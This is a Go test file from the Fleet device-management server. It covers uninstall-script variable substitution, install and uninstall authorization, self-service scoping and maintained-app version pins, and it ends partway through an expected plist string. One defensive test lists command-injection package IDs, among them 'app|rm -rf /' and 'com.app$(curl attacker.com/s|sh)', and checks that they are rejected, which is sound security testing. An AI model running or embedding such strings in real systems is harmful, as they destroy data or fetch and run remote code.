package service

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"database/sql"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	ma "github.com/fleetdm/fleet/v4/ee/maintained-apps"
	"github.com/fleetdm/fleet/v4/pkg/file"
	"github.com/fleetdm/fleet/v4/pkg/fleethttp"
	"github.com/fleetdm/fleet/v4/pkg/optjson"
	"github.com/fleetdm/fleet/v4/server/authz"
	"github.com/fleetdm/fleet/v4/server/config"
	authz_ctx "github.com/fleetdm/fleet/v4/server/contexts/authz"
	"github.com/fleetdm/fleet/v4/server/contexts/ctxdb"
	"github.com/fleetdm/fleet/v4/server/contexts/license"
	"github.com/fleetdm/fleet/v4/server/contexts/viewer"
	"github.com/fleetdm/fleet/v4/server/datastore/s3"
	"github.com/fleetdm/fleet/v4/server/dev_mode"
	"github.com/fleetdm/fleet/v4/server/fleet"
	"github.com/fleetdm/fleet/v4/server/mock"
	redismock "github.com/fleetdm/fleet/v4/server/mock/redis"
	svcmock "github.com/fleetdm/fleet/v4/server/mock/service"
	mocksoftware "github.com/fleetdm/fleet/v4/server/mock/software"
	"github.com/fleetdm/fleet/v4/server/ptr"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestPreProcessUninstallScript(t *testing.T) {
	t.Parallel()
	input := `
blah$PACKAGE_IDS
pkgids=$PACKAGE_ID
they are $PACKAGE_ID, right $MY_SECRET?
quotes for "$PACKAGE_ID"
blah${PACKAGE_ID}withConcat
quotes and braces for "${PACKAGE_ID}"
${PACKAGE_ID}`

	payload := fleet.UploadSoftwareInstallerPayload{
		Extension:       "exe",
		UninstallScript: input,
		PackageIDs:      []string{"com.foo"},
	}

	require.NoError(t, preProcessUninstallScript(&payload))
	expected := `
blah$PACKAGE_IDS
pkgids='com.foo'
they are 'com.foo', right $MY_SECRET?
quotes for 'com.foo'
blah'com.foo'withConcat
quotes and braces for 'com.foo'
'com.foo'`
	assert.Equal(t, expected, payload.UninstallScript)

	payload = fleet.UploadSoftwareInstallerPayload{
		Extension:       "pkg",
		UninstallScript: input,
		PackageIDs:      []string{"com.foo", "com.bar"},
	}
	require.NoError(t, preProcessUninstallScript(&payload))
	expected = `
blah$PACKAGE_IDS
pkgids=(
  'com.foo'
  'com.bar'
)
they are (
  'com.foo'
  'com.bar'
), right $MY_SECRET?
quotes for (
  'com.foo'
  'com.bar'
)
blah(
  'com.foo'
  'com.bar'
)withConcat
quotes and braces for (
  'com.foo'
  'com.bar'
)
(
  'com.foo'
  'com.bar'
)`
	assert.Equal(t, expected, payload.UninstallScript)

	payload.UninstallScript = "$UPGRADE_CODE"
	require.Error(t, preProcessUninstallScript(&payload))

	payload.UpgradeCode = "foo"
	require.NoError(t, preProcessUninstallScript(&payload))
	assert.Equal(t, `'foo'`, payload.UninstallScript)

	payload = fleet.UploadSoftwareInstallerPayload{
		Extension:       "msi",
		UninstallScript: "$PACKAGE_ID $UPGRADE_CODE",
		UpgradeCode:     "foo",
	}
	require.NoError(t, preProcessUninstallScript(&payload))
	assert.Equal(t, `$PACKAGE_ID 'foo'`, payload.UninstallScript)
}

func TestPreProcessUninstallScriptMaliciousInput(t *testing.T) {
	t.Parallel()

	maliciousIDs := []struct {
		name string
		id   string
	}{
		{"command substitution", "com.app$(id)"},
		{"backtick execution", "app`id`"},
		{"pipe injection", "app|rm -rf /"},
		{"semicolon injection", "app;curl attacker.com"},
		{"ampersand injection", "app&wget evil.com"},
		{"redirect injection", "app>file"},
		{"subshell injection", "com.app$(curl attacker.com/s|sh)"},
		{"single quote escape attempt", "app'$(id)'"},
		{"double quote injection", `app"$(id)"`},
		{"backslash injection", `app\nid`},
		{"newline injection", "app\nid"},
	}

	for _, tc := range maliciousIDs {
		t.Run(tc.name, func(t *testing.T) {
			payload := fleet.UploadSoftwareInstallerPayload{
				Extension:       "deb",
				UninstallScript: "$PACKAGE_ID",
				PackageIDs:      []string{tc.id},
			}
			require.Error(t, preProcessUninstallScript(&payload), "expected error for malicious input: %s", tc.id)
		})
	}

	// Verify valid identifiers still pass
	validIDs := []string{
		"com.example.app",
		"ruby",
		"org.mozilla.firefox",
		"{12345-ABCDE-67890}",
		"Microsoft.VisualStudioCode",
		"package/name",
		"my-app_v2.0+build1",
	}
	for _, id := range validIDs {
		payload := fleet.UploadSoftwareInstallerPayload{
			Extension:       "deb",
			UninstallScript: "$PACKAGE_ID",
			PackageIDs:      []string{id},
		}
		require.NoError(t, preProcessUninstallScript(&payload), "expected no error for valid input: %s", id)
	}
}

func TestPreProcessUninstallScriptSkipsValidationWhenNoTemplateVars(t *testing.T) {
	t.Parallel()

	// Non-ASCII package ID that would fail the safeIdentifierRegex validation
	nonASCIIID := "CrossCore\u00ae Embedded Studio v3.0.2"

	t.Run("non-ASCII ID succeeds when script has no template vars", func(t *testing.T) {
		payload := fleet.UploadSoftwareInstallerPayload{
			Extension:       "exe",
			UninstallScript: `$softwareName = "CrossCore Embedded Studio"`,
			PackageIDs:      []string{nonASCIIID},
		}
		require.NoError(t, preProcessUninstallScript(&payload))
		assert.Equal(t, `$softwareName = "CrossCore Embedded Studio"`, payload.UninstallScript)
	})

	t.Run("non-ASCII ID succeeds when script uses PACKAGE_ID", func(t *testing.T) {
		payload := fleet.UploadSoftwareInstallerPayload{
			Extension:       "exe",
			UninstallScript: "$PACKAGE_ID",
			PackageIDs:      []string{nonASCIIID},
		}
		require.NoError(t, preProcessUninstallScript(&payload))
		assert.Contains(t, payload.UninstallScript, "'"+nonASCIIID+"'")
	})

	t.Run("non-ASCII upgrade code succeeds when script has no UPGRADE_CODE", func(t *testing.T) {
		payload := fleet.UploadSoftwareInstallerPayload{
			Extension:       "msi",
			UninstallScript: "msiexec /x $PACKAGE_ID /quiet",
			PackageIDs:      []string{"valid-id"},
			UpgradeCode:     "code\u00ae",
		}
		require.NoError(t, preProcessUninstallScript(&payload))
		assert.Contains(t, payload.UninstallScript, "'valid-id'")
	})

	t.Run("non-ASCII upgrade code succeeds when script uses UPGRADE_CODE", func(t *testing.T) {
		payload := fleet.UploadSoftwareInstallerPayload{
			Extension:       "msi",
			UninstallScript: "msiexec /x $UPGRADE_CODE /quiet",
			PackageIDs:      []string{"valid-id"},
			UpgradeCode:     "code\u00ae",
		}
		require.NoError(t, preProcessUninstallScript(&payload))
		assert.Contains(t, payload.UninstallScript, "'code\u00ae'")
	})

	t.Run("dmg skips validation entirely", func(t *testing.T) {
		payload := fleet.UploadSoftwareInstallerPayload{
			Extension:       "dmg",
			UninstallScript: "$PACKAGE_ID\n\necho 'foo'",
			PackageIDs:      []string{nonASCIIID},
		}
		require.NoError(t, preProcessUninstallScript(&payload))
		require.Equal(t, "$PACKAGE_ID\n\necho 'foo'", payload.UninstallScript) // confirm no variable substitution
	})

	t.Run("zip skips validation entirely", func(t *testing.T) {
		payload := fleet.UploadSoftwareInstallerPayload{
			Extension:       "zip",
			UninstallScript: "$PACKAGE_ID\n\necho 'foo'",
			PackageIDs:      []string{nonASCIIID},
		}
		require.NoError(t, preProcessUninstallScript(&payload))
		require.Equal(t, "$PACKAGE_ID\n\necho 'foo'", payload.UninstallScript) // confirm no variable substitution
	})

	t.Run("empty PackageIDs skips processing", func(t *testing.T) {
		payload := fleet.UploadSoftwareInstallerPayload{
			Extension:       "exe",
			UninstallScript: "$PACKAGE_ID",
			PackageIDs:      []string{},
		}
		require.NoError(t, preProcessUninstallScript(&payload))
		require.Equal(t, "$PACKAGE_ID", payload.UninstallScript) // confirm no variable substitution
	})
}

func TestInstallUninstallAuth(t *testing.T) {
	t.Parallel()
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	ds.AppConfigFunc = func(ctx context.Context) (*fleet.AppConfig, error) {
		return &fleet.AppConfig{}, nil
	}
	ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
		return &fleet.Host{
			OrbitNodeKey: ptr.String("orbit_key"),
			Platform:     "darwin",
			TeamID:       ptr.Uint(1),
		}, nil
	}
	ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint,
		withScriptContents bool,
	) (*fleet.SoftwareInstaller, error) {
		return &fleet.SoftwareInstaller{
			Name:     "installer.pkg",
			Platform: "darwin",
			TeamID:   ptr.Uint(1),
		}, nil
	}
	mockSoftwarePackagesFromMetadata(ds)
	ds.GetHostLastInstallDataFunc = func(ctx context.Context, hostID uint, installerID uint) (*fleet.HostLastInstallData, error) {
		return nil, nil
	}
	ds.ResetNonPolicyInstallAttemptsFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint) error {
		return nil
	}
	ds.InsertSoftwareInstallRequestFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint, opts fleet.HostSoftwareInstallOptions) (string,
		error,
	) {
		return "request_id", nil
	}
	ds.GetAnyScriptContentsFunc = func(ctx context.Context, id uint) ([]byte, error) {
		return []byte("script"), nil
	}
	ds.InsertSoftwareUninstallRequestFunc = func(ctx context.Context, executionID string, hostID uint, softwareInstallerID uint, selfService bool) error {
		return nil
	}

	ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID, hostID uint) (bool, error) {
		return true, nil
	}

	testCases := []struct {
		name       string
		user       *fleet.User
		shouldFail bool
	}{
		{
			"global admin",
			&fleet.User{GlobalRole: ptr.String(fleet.RoleAdmin)},
			false,
		},
		{
			"global maintainer",
			&fleet.User{GlobalRole: ptr.String(fleet.RoleMaintainer)},
			false,
		},
		{
			"global observer",
			&fleet.User{GlobalRole: ptr.String(fleet.RoleObserver)},
			true,
		},
		{
			"team admin",
			&fleet.User{Teams: []fleet.UserTeam{{Team: fleet.Team{ID: 1}, Role: fleet.RoleAdmin}}},
			false,
		},
		{
			"team maintainer",
			&fleet.User{Teams: []fleet.UserTeam{{Team: fleet.Team{ID: 1}, Role: fleet.RoleMaintainer}}},
			false,
		},
		{
			"team observer",
			&fleet.User{Teams: []fleet.UserTeam{{Team: fleet.Team{ID: 1}, Role: fleet.RoleObserver}}},
			true,
		},
	}
	for _, tt := range testCases {
		t.Run(tt.name, func(t *testing.T) {
			ctx := viewer.NewContext(context.Background(), viewer.Viewer{User: tt.user})
			checkAuthErr(t, tt.shouldFail, svc.InstallSoftwareTitle(ctx, 1, 10))
			checkAuthErr(t, tt.shouldFail, svc.UninstallSoftwareTitle(ctx, 1, 10))
		})
	}
}

func TestUninstallSoftwareTitle(t *testing.T) {
	t.Parallel()
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	host := &fleet.Host{
		OrbitNodeKey: ptr.String("orbit_key"),
		Platform:     "darwin",
		TeamID:       ptr.Uint(1),
	}

	ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
		return host, nil
	}

	ds.AppConfigFunc = func(ctx context.Context) (*fleet.AppConfig, error) {
		return &fleet.AppConfig{}, nil
	}

	host.ScriptsEnabled = ptr.Bool(false)
	require.ErrorContains(t, svc.UninstallSoftwareTitle(context.Background(), 1, 10), fleet.RunScriptsOrbitDisabledErrMsg)
}

// TestUninstallSoftwareTitleSelfServiceScope covers the My Device uninstall path
// resolving its package the same way the self-service install path does, while
// callers acting with a role keep the unscoped lookup.
func TestUninstallSoftwareTitleSelfServiceScope(t *testing.T) {
	t.Parallel()

	const (
		selfServiceInstallerID    = uint(1)
		notSelfServiceInstallerID = uint(2)
	)

	deviceContext := func() context.Context {
		authzCtx := &authz_ctx.AuthorizationContext{}
		authzCtx.SetAuthnMethod(authz_ctx.AuthnDeviceToken)
		return authz_ctx.NewContext(context.Background(), authzCtx)
	}
	adminContext := func() context.Context {
		return viewer.NewContext(context.Background(), viewer.Viewer{
			User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
		})
	}
	pkg := func(id uint, selfService bool) *fleet.SoftwareInstaller {
		return &fleet.SoftwareInstaller{
			InstallerID: id,
			Name:        "installer.pkg",
			Platform:    "darwin",
			TeamID:      new(uint(1)),
			SelfService: selfService,
		}
	}

	testCases := []struct {
		name string
		// packages of the title, first-added first.
		packages []*fleet.SoftwareInstaller
		// inScope reports label scoping per installer ID; missing means in scope.
		outOfScope map[uint]bool
		asAdmin    bool

		wantErrContains string
		wantInstallerID uint
	}{
		{
			name:            "device, self-service and in scope",
			packages:        []*fleet.SoftwareInstaller{pkg(selfServiceInstallerID, true)},
			wantInstallerID: selfServiceInstallerID,
		},
		{
			name:            "device, not self-service",
			packages:        []*fleet.SoftwareInstaller{pkg(notSelfServiceInstallerID, false)},
			wantErrContains: "not available through self-service",
		},
		{
			name:            "device, self-service but out of label scope",
			packages:        []*fleet.SoftwareInstaller{pkg(selfServiceInstallerID, true)},
			outOfScope:      map[uint]bool{selfServiceInstallerID: true},
			wantErrContains: "isn't member of the labels",
		},
		{
			name:            "device, not self-service and out of label scope",
			packages:        []*fleet.SoftwareInstaller{pkg(notSelfServiceInstallerID, false)},
			outOfScope:      map[uint]bool{notSelfServiceInstallerID: true},
			wantErrContains: "isn't member of the labels",
		},
		{
			name:            "device, title has no packages",
			packages:        []*fleet.SoftwareInstaller{},
			wantErrContains: "not available for uninstall",
		},
		{
			// First-added wins on the install path, so it has to win here too.
			name: "device, several eligible packages",
			packages: []*fleet.SoftwareInstaller{
				pkg(selfServiceInstallerID, true),
				pkg(notSelfServiceInstallerID+1, true),
			},
			wantInstallerID: selfServiceInstallerID,
		},
		{
			// The first-added package is ineligible, so the next one is used.
			name: "device, first-added package not self-service",
			packages: []*fleet.SoftwareInstaller{
				pkg(notSelfServiceInstallerID, false),
				pkg(notSelfServiceInstallerID+1, true),
			},
			wantInstallerID: notSelfServiceInstallerID + 1,
		},
		{
			name: "device, first-added package out of scope",
			packages: []*fleet.SoftwareInstaller{
				pkg(selfServiceInstallerID, true),
				pkg(notSelfServiceInstallerID+1, true),
			},
			outOfScope:      map[uint]bool{selfServiceInstallerID: true},
			wantInstallerID: notSelfServiceInstallerID + 1,
		},
		{
			// A role-bearing caller can still remove ineligible software.
			name:            "admin, not self-service and out of label scope",
			packages:        []*fleet.SoftwareInstaller{pkg(notSelfServiceInstallerID, false)},
			outOfScope:      map[uint]bool{notSelfServiceInstallerID: true},
			asAdmin:         true,
			wantInstallerID: notSelfServiceInstallerID,
		},
	}

	for _, tt := range testCases {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			ds := new(mock.Store)
			svc := newTestService(t, ds)

			ds.AppConfigFunc = func(ctx context.Context) (*fleet.AppConfig, error) {
				return &fleet.AppConfig{}, nil
			}
			ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
				return &fleet.Host{
					ID:           id,
					OrbitNodeKey: new("orbit_key"),
					Platform:     "darwin",
					TeamID:       new(uint(1)),
				}, nil
			}
			ds.GetSoftwarePackagesByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) ([]*fleet.SoftwareInstaller, error) {
				return tt.packages, nil
			}
			ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint,
				withScriptContents bool,
			) (*fleet.SoftwareInstaller, error) {
				if len(tt.packages) == 0 {
					return nil, &notFoundError{}
				}
				return tt.packages[0], nil
			}
			ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID, hostID uint) (bool, error) {
				return !tt.outOfScope[installerID], nil
			}
			ds.GetHostLastInstallDataFunc = func(ctx context.Context, hostID, installerID uint) (*fleet.HostLastInstallData, error) {
				return nil, nil
			}
			ds.GetAnyScriptContentsFunc = func(ctx context.Context, id uint) ([]byte, error) {
				return []byte("script"), nil
			}
			var gotInstallerID uint
			var gotSelfService bool
			ds.InsertSoftwareUninstallRequestFunc = func(ctx context.Context, executionID string, hostID uint, softwareInstallerID uint,
				selfService bool,
			) error {
				gotInstallerID = softwareInstallerID
				gotSelfService = selfService
				return nil
			}

			ctx := deviceContext()
			if tt.asAdmin {
				ctx = adminContext()
			}

			err := svc.UninstallSoftwareTitle(ctx, 1, 10)

			// The unscoped lookup ignores self-service and label scope, so a My
			// Device caller must never reach it, whatever the outcome.
			require.Equal(t, tt.asAdmin, ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFuncInvoked)

			if tt.wantErrContains != "" {
				require.ErrorContains(t, err, tt.wantErrContains)
				require.False(t, ds.InsertSoftwareUninstallRequestFuncInvoked)
				return
			}

			require.NoError(t, err)
			require.True(t, ds.InsertSoftwareUninstallRequestFuncInvoked)
			require.Equal(t, tt.wantInstallerID, gotInstallerID)
			require.Equal(t, !tt.asAdmin, gotSelfService)
		})
	}
}

func TestInstallSoftwareTitleAllowsPersonallyEnrolledDevices(t *testing.T) {
	t.Parallel()
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	// Personally-enrolled iOS/iPadOS hosts must reach the install lookup; the
	// BYOD gate that previously short-circuited them is removed in #43998.
	// Returning NotFound from the in-house and VPP app lookups makes the code
	// surface the standard "title not available" error — proving we got past
	// the old gate without entangling this test in the install flow.
	ds.GetInHouseAppMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) (*fleet.SoftwareInstaller, error) {
		return nil, nil
	}
	ds.ListHostAppStoreAppVersionsFunc = func(ctx context.Context, host *fleet.Host) (map[uint]*fleet.HostAppStoreAppVersion, error) {
		return map[uint]*fleet.HostAppStoreAppVersion{}, nil
	}

	ctx := viewer.NewContext(context.Background(), viewer.Viewer{User: &fleet.User{GlobalRole: ptr.String(fleet.RoleAdmin)}})

	host := &fleet.Host{
		UUID:         "personal-ios",
		OrbitNodeKey: ptr.String("orbit_key"),
		Platform:     "ios",
		TeamID:       ptr.Uint(1),
		MDM: fleet.MDMHostData{
			EnrollmentStatus: ptr.String(string(fleet.MDMEnrollStatusPersonal)),
		},
	}

	ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
		return host, nil
	}

	err := svc.InstallSoftwareTitle(ctx, 1, 10)
	require.Error(t, err)
	require.NotContains(t, err.Error(), fleet.InstallSoftwarePersonalAppleDeviceErrMsg,
		"BYOD gate must no longer block install for personally-enrolled iOS/iPadOS hosts")
	require.ErrorContains(t, err, "Software title is not available for install",
		"control flow must reach the standard not-found path")
}

func TestSoftwareInstallerPayloadFromSlug(t *testing.T) {
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	installerBytes := []byte("1password")
	h := sha256.New()
	_, err := h.Write(installerBytes)
	require.NoError(t, err)
	onePasswordSHA := hex.EncodeToString(h.Sum(nil))

	manifestServer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		slug := strings.TrimPrefix(strings.TrimSuffix(r.URL.Path, ".json"), "/")

		var versions []*ma.FMAManifestApp
		versions = append(versions, &ma.FMAManifestApp{
			Version: "1",
			Queries: ma.FMAQueries{
				Exists: "SELECT 1 FROM osquery_info;",
			},
			InstallerURL:       fmt.Sprintf("/installer-%s.zip", slug),
			InstallScriptRef:   "installscript",
			UninstallScriptRef: "uninstallscript",
			DefaultCategories:  []string{"Productivity"},
		})

		manifest := ma.FMAManifestFile{
			Versions: versions,
			Refs: map[string]string{
				"installscript":   "echo 'installing'",
				"uninstallscript": "echo 'uninstalling'",
			},
		}

		switch slug {
		case "":
			w.WriteHeader(http.StatusNotFound)
			return

		case "1password/darwin":
			manifest.Versions[0].SHA256 = onePasswordSHA

		case "google-chrome/darwin":
			manifest.Versions[0].SHA256 = "no_check"
		}

		err := json.NewEncoder(w).Encode(manifest)
		require.NoError(t, err)
	}))
	t.Cleanup(manifestServer.Close)
	dev_mode.SetOverride("FLEET_DEV_MAINTAINED_APPS_BASE_URL", manifestServer.URL, t)

	ds.GetMaintainedAppBySlugFunc = func(ctx context.Context, slug string, teamID *uint) (*fleet.MaintainedApp, error) {
		return &fleet.MaintainedApp{
			ID:               1,
			Name:             "1Password",
			Platform:         "darwin",
			UniqueIdentifier: "com.1password.1password",
			Slug:             "1password/darwin",
		}, nil
	}
	payload := fleet.SoftwareInstallerPayload{Slug: ptr.String("1password/darwin")}
	err = svc.maintainedAppFromSlug(context.Background(), &payload)
	require.NoError(t, err)
	err = svc.softwareInstallerPayloadFromMaintainedApp(context.Background(), &payload, nil)
	require.NoError(t, err)
	assert.NotEmpty(t, payload.URL)
	assert.Equal(t, onePasswordSHA, payload.SHA256)
	assert.NotEmpty(t, payload.InstallScript)
	assert.NotEmpty(t, payload.UninstallScript)
	assert.True(t, payload.FleetMaintained)

	ds.GetMaintainedAppBySlugFunc = func(ctx context.Context, slug string, teamID *uint) (*fleet.MaintainedApp, error) {
		return &fleet.MaintainedApp{
			ID:               1,
			Name:             "Google Chrome",
			Platform:         "darwin",
			UniqueIdentifier: "com.google.Chrome",
			Slug:             "google-chrome/darwin",
		}, nil
	}
	payload = fleet.SoftwareInstallerPayload{Slug: ptr.String("google-chrome/darwin")}
	err = svc.maintainedAppFromSlug(context.Background(), &payload)
	require.NoError(t, err)
	err = svc.softwareInstallerPayloadFromMaintainedApp(context.Background(), &payload, nil)
	require.NoError(t, err)
	assert.NotEmpty(t, payload.URL)
	assert.Empty(t, payload.SHA256)
	assert.NotEmpty(t, payload.InstallScript)
	assert.NotEmpty(t, payload.UninstallScript)
	assert.True(t, payload.FleetMaintained)

	payload = fleet.SoftwareInstallerPayload{URL: "https://fleetdm.com"}
	err = svc.maintainedAppFromSlug(context.Background(), &payload)
	require.NoError(t, err)
	assert.Nil(t, payload.Slug)
	assert.Nil(t, payload.MaintainedApp)
	assert.Equal(t, "https://fleetdm.com", payload.URL)
	assert.Empty(t, payload.SHA256)
	assert.Empty(t, payload.InstallScript)
	assert.Empty(t, payload.UninstallScript)
	assert.False(t, payload.FleetMaintained)

	ds.GetMaintainedAppBySlugFunc = func(ctx context.Context, slug string, teamID *uint) (*fleet.MaintainedApp, error) {
		return &fleet.MaintainedApp{
			ID:               1,
			Name:             "1Password",
			Platform:         "darwin",
			UniqueIdentifier: "com.1password.1password",
			Slug:             "1password/darwin",
			TitleID:          new(uint(1)),
		}, nil
	}

	// Newest download first, and it is on a major the pin doesn't allow.
	ds.GetFleetMaintainedVersionsByTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) ([]fleet.FleetMaintainedVersion, error) {
		return []fleet.FleetMaintainedVersion{{ID: 1, Version: "27.0.0"}, {ID: 2, Version: "26.0.0"}}, nil
	}

	ds.GetCachedFMAInstallerMetadataFunc = func(ctx context.Context, teamID *uint, fmaID uint, version string) (*fleet.MaintainedApp, error) {
		return &fleet.MaintainedApp{
			ID:               1,
			Name:             "1Password",
			Platform:         "darwin",
			UniqueIdentifier: "com.1password.1password",
			Slug:             "1password/darwin",
			Version:          version,
		}, nil
	}

	versionPinValidationTests := []struct {
		name    string
		version string
		wantErr string
	}{
		{
			name:    "valid",
			version: "^26",
		},
		{
			name:    "no version",
			version: "^",
			wantErr: errEmptyCaretVersion.Error(),
		},
		{
			name:    "invalid version",
			version: "^26.0",
			wantErr: errNonMajorVersion.Error(),
		},
	}

	for _, vt := range versionPinValidationTests {
		t.Run(vt.name, func(t *testing.T) {
			payload := fleet.SoftwareInstallerPayload{Slug: ptr.String("1password/darwin"), RollbackVersion: vt.version}
			err = svc.maintainedAppFromSlug(context.Background(), &payload)
			if vt.wantErr != "" {
				require.Error(t, err)
				require.ErrorContains(t, err, vt.wantErr)
			} else {
				require.NoError(t, err)
				err = svc.softwareInstallerPayloadFromMaintainedApp(context.Background(), &payload, nil)
				require.NoError(t, err)
				// RollbackVersion must be left as the user typed it, including a caret, so the pin expression
				// survives downstream and is persisted to software_title_team_pins.
				require.Equal(t, vt.version, payload.RollbackVersion)
				// The cached version on the pinned major, not the newer download on another major.
				require.Equal(t, "26.0.0", payload.MaintainedApp.Version)
			}
		})
	}
}

func TestFMASlugLookupSkipsFleetJoin(t *testing.T) {
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	manifestServer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		err := json.NewEncoder(w).Encode(ma.FMAManifestFile{
			Versions: []*ma.FMAManifestApp{{
				Version:            "27.0.0",
				Queries:            ma.FMAQueries{Exists: "SELECT 1 FROM osquery_info;"},
				InstallerURL:       "/installer.zip",
				SHA256:             "no_check",
				InstallScriptRef:   "installscript",
				UninstallScriptRef: "uninstallscript",
			}},
			Refs: map[string]string{"installscript": "echo 'installing'", "uninstallscript": "echo 'uninstalling'"},
		})
		assert.NoError(t, err)
	}))
	t.Cleanup(manifestServer.Close)
	dev_mode.SetOverride("FLEET_DEV_MAINTAINED_APPS_BASE_URL", manifestServer.URL, t)

	var lookups []*uint
	hasTitle := true
	var fleetLookupErr error
	ds.GetMaintainedAppBySlugFunc = func(ctx context.Context, slug string, teamID *uint) (*fleet.MaintainedApp, error) {
		lookups = append(lookups, teamID)
		app := &fleet.MaintainedApp{ID: 1, Name: "1Password", Platform: "darwin", Slug: slug, UniqueIdentifier: "com.1password.1password"}
		if teamID != nil && fleetLookupErr != nil {
			return nil, fleetLookupErr
		}
		if teamID != nil && hasTitle {
			app.TitleID = new(uint(1))
		}
		return app, nil
	}
	ds.GetFleetMaintainedVersionsByTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) ([]fleet.FleetMaintainedVersion, error) {
		return []fleet.FleetMaintainedVersion{{ID: 1, Version: "27.0.0"}, {ID: 2, Version: "26.1.0"}}, nil
	}
	ds.GetCachedFMAInstallerMetadataFunc = func(ctx context.Context, teamID *uint, fmaID uint, version string) (*fleet.MaintainedApp, error) {
		return &fleet.MaintainedApp{ID: 1, Version: version}, nil
	}

	newPayload := func(t *testing.T, pin string) *fleet.SoftwareInstallerPayload {
		lookups = nil
		payload := &fleet.SoftwareInstallerPayload{Slug: new("1password/darwin"), RollbackVersion: pin}
		require.NoError(t, svc.maintainedAppFromSlug(t.Context(), payload))
		require.Equal(t, []*uint{nil}, lookups)
		return payload
	}

	for name, fleetID := range map[string]*uint{"unassigned": nil, "fleet 5": new(uint(5))} {
		t.Run("caret pin resolves title once, "+name, func(t *testing.T) {
			hasTitle = true
			payload := newPayload(t, "^26")
			require.NoError(t, svc.softwareInstallerPayloadFromMaintainedApp(t.Context(), payload, fleetID))
			require.Len(t, lookups, 2)
			require.NotNil(t, lookups[1])
			require.Equal(t, ptr.ValOrZero(fleetID), *lookups[1])
			require.Equal(t, "26.1.0", payload.MaintainedApp.Version)
		})
	}

	t.Run("caret pin without a title", func(t *testing.T) {
		hasTitle = false
		payload := newPayload(t, "^26")
		err := svc.softwareInstallerPayloadFromMaintainedApp(t.Context(), payload, new(uint(5)))
		require.ErrorContains(t, err, errMajorVersionNotFound.Error())
		require.Len(t, lookups, 2)
	})

	t.Run("fleet lookup not found", func(t *testing.T) {
		fleetLookupErr = &notFoundError{}
		t.Cleanup(func() { fleetLookupErr = nil })
		payload := newPayload(t, "^26")
		err := svc.softwareInstallerPayloadFromMaintainedApp(t.Context(), payload, new(uint(5)))
		require.ErrorContains(t, err, errMajorVersionNotFound.Error())
	})

	t.Run("fleet lookup fails", func(t *testing.T) {
		sentinel := errors.New("db down")
		fleetLookupErr = sentinel
		t.Cleanup(func() { fleetLookupErr = nil })
		payload := newPayload(t, "^26")
		err := svc.softwareInstallerPayloadFromMaintainedApp(t.Context(), payload, new(uint(5)))
		require.ErrorIs(t, err, sentinel)
	})

	t.Run("caret pin on the downloaded major", func(t *testing.T) {
		payload := newPayload(t, "^27")
		require.NoError(t, svc.softwareInstallerPayloadFromMaintainedApp(t.Context(), payload, new(uint(5))))
		require.Len(t, lookups, 1)
	})

	t.Run("no pin", func(t *testing.T) {
		payload := newPayload(t, "")
		require.NoError(t, svc.softwareInstallerPayloadFromMaintainedApp(t.Context(), payload, new(uint(5))))
		require.Len(t, lookups, 1)
	})
}

func TestGetInHouseAppManifest(t *testing.T) {
	ds := new(mock.Store)
	svc := newTestService(t, ds)
	ctx := context.Background()

	const validToken = "00000000-0000-0000-0000-000000000001"

	ds.AppConfigFunc = func(ctx context.Context) (*fleet.AppConfig, error) {
		return &fleet.AppConfig{ServerSettings: fleet.ServerSettings{ServerURL: "https://example.com"}}, nil
	}

	ds.GetInHouseAppInstallTokenMetadataFunc = func(ctx context.Context, token string) (*fleet.InHouseAppInstallTokenMetadata, error) {
		if token == validToken {
			return &fleet.InHouseAppInstallTokenMetadata{
				Token:           validToken,
				SoftwareTitleID: 1,
				TeamID:          0,
				HostID:          7,
				ExpiresAt:       time.Now().Add(time.Hour),
			}, nil
		}
		return nil, &notFoundError{}
	}

	ds.GetInHouseAppMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) (*fleet.SoftwareInstaller, error) {
		if titleID == 1 {
			return &fleet.SoftwareInstaller{
				BundleIdentifier: "com.foo.bar",
				Version:          "1.2.3",
				SoftwareTitle:    "test in-house app",
				StorageID:        "123storageid",
			}, nil
		}

		return nil, &notFoundError{}
	}

	expected := `
<plist version="1.0">
  <dict>
    <key>items</key>
    <array>
      <dict>
        <key>assets</key>
        <array>
          <dict>
            <key>kind</key>
            <string>software-package</string>
            <key>url</key>
            <string>https://example.com/api/latest/fleet/software/titles/1/in_house_app/00000000-0000-0000-0000-000000000001</string>
          </dict>
          <dict>
            <key>kind</key>
            <string>display-image</string>
            <key>needs-shine</key>
            <true/>
            <key>url</key>
            <string/>
          </dict>
        </array>
        <key>metadata</key>
        <dict>
          <key>bundle-identifier</key>
          <string>com.foo.bar</string>
          <key>bundle-version</key>
          <string>1.2.3</string>
          <key>kind</key>
          <string>software</string>
          <key>title</key>
          <string>test in-house app</string>
        </dict>
      </dict>
